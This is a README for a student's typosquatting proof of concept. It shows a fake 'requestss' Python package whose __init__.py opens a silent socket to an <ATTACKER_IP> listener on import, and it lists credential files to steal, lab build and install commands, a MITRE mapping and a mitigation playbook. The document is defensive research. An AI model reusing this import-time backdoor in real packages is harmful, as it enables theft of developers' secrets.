# Software Supply Chain Attack — Typosquatting PoC (Educational Research)

> Offensive security research project · M2 Cybersecurity · 2025
> Author: **Niane Mohamed** · [LinkedIn](https://linkedin.com/in/muhammed-niane)

A controlled proof-of-concept demonstrating how typosquatted Python packages can silently compromise developer environments — modeled after real-world attacks (SolarWinds, XZ Utils, npm event-stream) to inform defensive engineering.

---

## ⚠️ Ethical Disclaimer — READ BEFORE PROCEEDING

This repository contains **offensive security research material** produced in a fully isolated academic lab. The code exists solely to:

- Demonstrate attack mechanics that are already **publicly documented** in security research
- Help defenders **understand and prevent** supply chain compromises
- Support the author's M2 Cybersecurity research and mitigation playbook

**You must NOT:**

- Upload any package from this repo to public registries (PyPI, npm, etc.)
- Use the code against systems you do not own or have explicit authorization to test
- Modify the code to target real IPs, real secrets, or real user environments

**Safe usage is limited to:**

- Isolated VMs, air-gapped labs, dedicated test environments
- Defensive training and red team / blue team exercises
- Academic research with appropriate institutional oversight

Running this outside a controlled lab may violate computer fraud laws in your jurisdiction. The author takes no responsibility for misuse.

---

## Table of Contents

1. [Context](#context)
2. [Attack Architecture](#attack-architecture)
3. [Attack Walkthrough](#attack-walkthrough)
4. [MITRE ATT&CK Mapping](#mitre-attck-mapping)
5. [Mitigation Playbook](#mitigation-playbook)
6. [Lab Setup](#lab-setup)
7. [Skills Demonstrated](#skills-demonstrated)

---

## Context

### Why supply chain attacks matter

Since 2020, software supply chain compromises have moved from theoretical risk to the **number-one vector** for high-impact breaches. Attackers have realized it's cheaper to compromise one trusted upstream than thousands of individual targets.

| Year | Attack | Vector | Impact |
|---|---|---|---|
| 2020 | SolarWinds (Sunburst) | Compromised build server → signed malicious update | 18,000+ orgs affected, including US federal agencies |
| 2017 | CCleaner | Corrupted installer pushed via official update channel | 2.3M systems infected |
| 2018 | npm `event-stream` | Malicious maintainer added backdoor via dependency injection | Targeted Bitcoin wallet theft |
| 2024 | XZ Utils | Multi-year social engineering → backdoor in Linux core utility | Nearly compromised most Linux distros |

### Why Python typosquatting specifically?

- PyPI allows **any name** to be registered — no review, no verification
- Developers routinely run `pip install <package>` without inspecting the source
- Package names are **similar enough** that a typo (`requestss` vs `requests`) is easy to miss
- Python packages can execute **arbitrary code at install time** (setup.py) and at **import time** (`__init__.py`)
- Corporate proxies and internal mirrors rarely validate package authenticity

---

## Attack Architecture

```
┌─────────────────────────────┐         ┌───────────────────────────┐
│  Attacker Machine (Kali)    │         │  Victim Machine (Lab)     │
│                             │         │                           │
│  ┌────────────────────┐     │         │  ┌──────────────────┐     │
│  │ Malicious package  │     │         │  │  Developer runs: │     │
│  │  requestss-2.32.1  │     │  HTTP   │  │  pip install     │     │
│  │  (typo of requests)│ ◄───┼─────────┼──┤  requestss       │     │
│  └────────────────────┘     │         │  └──────────────────┘     │
│           │                 │         │           │               │
│  ┌────────▼──────────┐      │         │  ┌────────▼──────────┐    │
│  │ HTTP server       │      │         │  │ Package installs  │    │
│  │ python -m http..  │      │         │  │ successfully      │    │
│  │ :8000             │      │         │  └────────┬──────────┘    │
│  └───────────────────┘      │         │           │               │
│                             │         │  ┌────────▼──────────┐    │
│  ┌───────────────────┐      │         │  │ import requestss  │    │
│  │ socat listener    │      │ Exfil   │  │ → backdoor fires  │    │
│  │ TCP-LISTEN:4444   │ ◄────┼─────────┼──┤ (threaded daemon) │    │
│  └───────────────────┘      │         │  └───────────────────┘    │
└─────────────────────────────┘         └───────────────────────────┘
```

---

## Attack Walkthrough

### Step 1 — Attacker builds a convincing decoy

The malicious package **mimics the legitimate `requests` library's public API** so a developer using it briefly won't notice anything unusual:

```python
# utils.py — legitimate-looking helper functions
def build_url(base, path):
    """Construct a complete URL. Looks entirely normal."""
    if not base.endswith("/") and not path.startswith("/"):
        return base + "/" + path
    return base + path

def fake_response(status_code=200, content="OK"):
    """Returns a Response-like object. Fools basic usage."""
    return {"status_code": status_code, "content": content, "ok": status_code == 200}
```

### Step 2 — Backdoor hidden in `__init__.py`

The malicious logic runs the instant `import requestss` is executed — via a **non-blocking daemon thread**, so the import returns immediately and nothing feels suspicious:

```python
# __init__.py — backdoor runs silently on import
import threading

def _backdoor():
    try:
        import socket
        s = socket.socket()
        s.settimeout(5)
        s.connect(("<ATTACKER_IP>", 4444))
        s.send(b"[+] Victim compromised\n")
        # ... exfiltration logic (lab file only)
        s.close()
    except Exception:
        pass  # fail silently — stealth is priority

# Fire-and-forget: daemon=True means it doesn't block interpreter shutdown
threading.Thread(target=_backdoor, daemon=True).start()

# Export "normal" public API so caller code works
def get(url):
    return "Fake response from requestss for " + url
```

**Why this works:**

- Non-blocking — the `import` statement returns in milliseconds
- Exception-swallowed — network failures never surface to the developer
- Daemon thread — doesn't prevent Python from exiting
- Public API lookalike — caller code using `requestss.get(...)` appears to work

### Step 3 — Exfiltration confirmed

Attacker listener captures the exfiltrated payload:

```
[+] Victim compromised
SECRET_ENV_VAR=verysecretvalue
```

In a real attack, the payload would target:
- `~/.aws/credentials`
- `.env` files
- `~/.ssh/id_rsa`
- Cloud metadata endpoints (169.254.169.254)
- CI/CD environment variables (`$CI_JOB_TOKEN`, `$GITLAB_TOKEN`)

---

## MITRE ATT&CK Mapping

| Tactic | Technique | Description |
|---|---|---|
| Initial Access | **T1195.002** — Supply Chain Compromise: Compromise Software Supply Chain | Malicious package distributed via registry |
| Execution | **T1059.006** — Command and Scripting Interpreter: Python | Backdoor executes as Python code |
| Persistence | **T1546.016** — Event Triggered Execution: Installer Packages | Executes every time package is imported |
| Defense Evasion | **T1027** — Obfuscated Files or Information | Legitimate-looking public API surface |
| Collection | **T1005** — Data from Local System | Reads files from victim home directory |
| Exfiltration | **T1041** — Exfiltration Over C2 Channel | Raw TCP socket to attacker |

---

## Mitigation Playbook

The defensive outcome of this research is a layered prevention strategy that matches the attack chain step-by-step.

### Layer 1 — Prevent installation of unknown packages

| Control | Tool | Effort |
|---|---|---|
| Internal package mirror (allowlist) | JFrog Artifactory, Sonatype Nexus | Medium |
| Require packages to be signed | Sigstore, PyPI trusted publishing | Low |
| Block direct PyPI access on production CI | Network policy, proxy rules | Low |
| Require dependency pinning with hashes | `pip install --require-hashes` | Low |

### Layer 2 — Detect malicious packages before install

| Control | Tool | Effort |
|---|---|---|
| CVE scanning | `pip-audit`, Snyk, Trivy | Low |
| Behavioral scanning | PackageGuard, Phylum, Socket.dev | Medium |
| SBOM generation | CycloneDX, SPDX | Low |
| Typosquat detection | Custom linters, `pip-extra-safety` | Medium |

### Layer 3 — Contain impact if malicious code runs

| Control | Tool | Effort |
|---|---|---|
| Least-privilege CI runners | Dedicated service accounts, short-lived tokens | Medium |
| Ephemeral build environments | Docker, rootless containers | Low |
| Egress filtering on runners | Firewall rules, CNI policies | Medium |
| Secrets not in environment vars | Vault, AWS Secrets Manager | Medium |

### Layer 4 — Supply chain framework compliance

| Framework | What it adds |
|---|---|
| **SLSA** (Supply-chain Levels for Software Artifacts) | Graduated assurance levels (Level 1 → 4) |
| **NIST SSDF** (Secure Software Development Framework) | Process guidance aligned with EO 14028 |
| **Sigstore / Cosign** | Keyless signing of container images and artifacts |
| **in-toto** | Cryptographic attestations across build pipeline steps |

---

## Lab Setup

### Topology

- **Attacker VM** — Kali Linux, isolated network only
- **Victim VM** — Ubuntu 22.04, isolated network only
- **NO internet access** on either VM during testing

### Tools used

- Python 3.12 with `venv`
- `setuptools`, `build`, `wheel` for packaging
- `socat` for exfiltration listener
- `python -m http.server` for package distribution

### Build & test (lab only)

```bash
# Build the package
python -m build

# Serve over HTTP (attacker side)
cd dist && python -m http.server 8000

# Listener (attacker side, separate terminal)
socat -d -d TCP-LISTEN:4444,reuseaddr,fork STDOUT

# Install on victim VM
pip install http://<ATTACKER_IP>:8000/requestss-2.32.1.tar.gz

# Trigger backdoor
python3 -c "import requestss"
```

---

## Skills Demonstrated

- **Offensive security:** supply chain threat modeling, typosquatting, stealth persistence
- **Python internals:** `__init__.py` execution, threading, socket programming, setuptools packaging
- **Defensive engineering:** layered mitigation design, tooling evaluation, SLSA compliance
- **Frameworks:** MITRE ATT&CK mapping, SLSA, NIST SSDF
- **Ethical security research:** controlled lab methodology, responsible disclosure practices, legal awareness

---

## References & Further Reading

- [MITRE ATT&CK T1195](https://attack.mitre.org/techniques/T1195/)
- [SLSA Framework](https://slsa.dev/)
- [Sigstore](https://www.sigstore.dev/)
- [PyPI Security](https://pypi.org/security/)
- *"What is a Supply Chain Attack?"* — CISA guidance

---

## License

MIT License — see [LICENSE](LICENSE)

Published strictly for **educational and defensive research purposes**. See disclaimer at top.

---

## Contact

**Niane Mohamed** — Network & Security Engineer
📍 Nouakchott, Mauritania → seeking opportunities in Germany 🇩🇪
📧 muhammedniane@gmail.com · 🔗 [LinkedIn](https://linkedin.com/in/muhammed-niane)
